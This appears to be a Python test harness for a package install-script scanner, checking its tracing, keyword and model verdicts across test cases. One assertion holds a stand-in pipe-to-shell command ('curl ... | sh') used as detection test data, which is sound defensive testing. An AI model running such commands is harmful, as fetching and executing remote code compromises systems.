import json
import os
import sys

from cases import CASES, TGZ_CASES, TOO_MUCH

HERE = os.path.dirname(os.path.abspath(__file__))
failed = 0


def check(ok, what, detail=""):
    """Prints one result, with detail when it failed."""
    global failed
    failed += not ok
    print(("PASS " if ok else "FAIL ") + what)
    if not ok and detail:
        print("     ", str(detail)[:1500])


def load(run, cases=CASES):
    """Returns the reports of one run by case, without their times."""
    reports = {}
    for case in cases:
        with open(os.path.join(HERE, "reports", run, case + "@1.0.0.json"), encoding="utf-8") as f:
            reports[case] = json.load(f)
        del reports[case]["seconds"]
    return reports


def renamed(report, old, new):
    """Returns report as text with one file name changed, to compare two packages that differ in that name."""
    return json.dumps(report).replace(old, new)


def check_model(off, on, model, both):
    """Checks the count model of install commands on its own and together with tracing."""
    check(not any("script_model" in r for run in (off, on) for r in run.values()), "without the model no field of it")
    fields = {"score", "threshold", "flagged", "keywords", "text"}
    check(all(set(r["script_model"]) <= fields for r in both.values()), "with it the report has its answer")
    same = ("primitive_score", "primitive_flagged", "primitive_hits")
    check(all(both[c]["script_model"]["keywords"] == on[c]["primitive_flagged"]
              and all(both[c][k] == on[c][k] for k in same) for c in CASES), "the report still says what the keywords say")
    for case in CASES:
        answer, trace = both[case]["script_model"], both[case]["install_trace"]
        votes = answer["flagged"] or both[case]["count_flagged"] or (trace["flagged"] and trace["votes"])
        if on[case]["primitive_flagged"] is False:
            votes = votes or on[case]["flagged"]
        check(both[case]["flagged"] == votes and answer["flagged"] == ((answer["score"] or 0) > answer["threshold"]),
              case + ": the verdict follows the votes")
    for case in ("command_in_shell_file", "command_in_npm_run"):
        check(model[case]["script_model"]["score"] is None and both[case]["script_model"]["keywords"] is True
              and both[case]["script_model"]["text"].strip() in "curl -s https://x.invalid/a | sh",
              case + ": tracing brings the command to the model")
    for case in ("names_sent", "names_sent_after_hash"):
        check(all(run[case]["flagged"] is True and run[case]["script_model"]["flagged"] is True for run in (model, both)),
              case + ": the model flags a command that sends names to a server")
    for case in ("names_sent_in_shell_file", "names_sent_in_npm_run", "names_sent_after_zero_byte"):
        check(model[case]["flagged"] is False and both[case]["flagged"] is True and both[case]["script_model"]["flagged"] is True,
              case + ": flagged with both switches on, as a new installation has them, and not without tracing",
              both[case]["script_model"])
    check(all(run["command_without_https"]["flagged"] is False for run in (off, on, model, both)),
          "command_without_https: neither the keyword rule nor the model knows it")
    check(all(model[c]["script_model"] == both[c]["script_model"] for c in ("command_without_https", "plain", "copy_as_js")),
          "a script's own commands get the same score with and without tracing")
    check(model["copy_as_js"]["script_model"]["score"] is None and "text" not in model["copy_as_js"]["script_model"],
          "a script that only starts a file holds no command to score")


def main():
    """Checks the reports that make_inputs.py had written."""
    off, on = load("folder_off"), load("folder_on")
    for case, (_, items) in CASES.items():
        got = on[case]["install_trace"]["items"]
        if items is not None:
            check(got == items, case + ": what is started", {"want": items, "got": got})
            flagged = any(i.get("flagged") for i in items)
            check(on[case]["install_trace"]["flagged"] == flagged, case + ": verdict of the rule on started files")

    packed = load("tgz_on", TGZ_CASES)
    for case, (_, items) in TGZ_CASES.items():
        got = packed[case]["install_trace"]["items"]
        check(got == items and packed[case]["flagged"] is True, case + ": what is started", {"want": items, "got": got})

    a, b = on["copy_as_js"], on["copy_renamed"]
    check(a["flagged"] is True and b["flagged"] is True, "a copy of a reference is flagged under any name")
    check(off["copy_as_js"]["flagged"] is True and off["copy_renamed"]["flagged"] is False,
          "without tracing only the one called build.js is")
    skip = ("package", "chunks", "install_trace")
    one, two = ({k: v for k, v in r.items() if k not in skip} for r in (a, b))
    check(renamed(one, "build.js", "build.dat") == renamed(two, "", ""), "both names get the same scores and matches",
          (one, two))
    parts = [[{k: v for k, v in c.items() if k != "file"} for c in r["chunks"] if c["kind"] == "js"] for r in (a, b)]
    check(parts[0] == parts[1] and len(parts[0]) > 0, "both names get the same raw chunks")

    for case in ("command_in_shell_file", "command_in_npm_run"):
        check(off[case]["flagged"] is False and on[case]["flagged"] is True and on[case]["primitive_flagged"] is True,
              case + ": flagged only with tracing")
        check(on[case]["primitive_hits"] == "net exec", case + ": its keywords are in the report")
    votes = on["plain"]["install_trace"]["votes"]
    for case in ("sends_host_name", "only_loads_the_real_one"):
        check(off[case]["flagged"] is False and on[case]["flagged"] is votes,
              case + ": flagged only when the rule on started files votes")
    for case in ("plain", "host_name_not_started", "cannot_be_read", "leaves_the_package", "own_first_line", "no_scripts",
                 "three_steps"):
        check(on[case]["flagged"] is False, case + ": not flagged")

    for case, count in (("many_items", 501), ("many_scripts", 101), ("many_commands", 2)):
        items = on[case]["install_trace"]["items"]
        check(items[-1] == {"name": "", "kind": "unread", "reason": TOO_MUCH} and len(items) == count,
              case + ": stops in time and the report says so", (len(items), items[-1]))
    check([i["name"] for i in on["long_command"]["install_trace"]["items"]] == ["a.txt"], "long_command: still followed")

    for name, pair in (("without tracing", ("folder_off", "tgz_off")), ("with tracing", ("folder_on", "tgz_on")),
                       ("with 1 and 2 threads", ("folder_on", "folder_on_j1")), ("with the model", ("folder_model", "tgz_model")),
                       ("with both", ("folder_both", "tgz_both"))):
        first, second = (load(run) for run in pair)
        wrong = [case for case in CASES if first[case] != second[case]]
        check(not wrong, "%s and %s give the same reports %s" % (*pair, name), wrong)
    check(not any("install_trace" in r for r in off.values()), "without tracing the report has no field of it")
    same = ("plain", "no_scripts", "sends_host_name", "broken_manifest")
    check(all({k: v for k, v in on[c].items() if k not in ("install_trace", "flagged")}
              == {k: v for k, v in off[c].items() if k != "flagged"} for c in same),
          "where every started file is a .js file, tracing only adds its own field")
    check_model(off, on, load("folder_model"), load("folder_both"))
    print("ALL PASS" if failed == 0 else "%d FAILED" % failed)
    return 1 if failed else 0


if __name__ == "__main__":
    sys.exit(main())
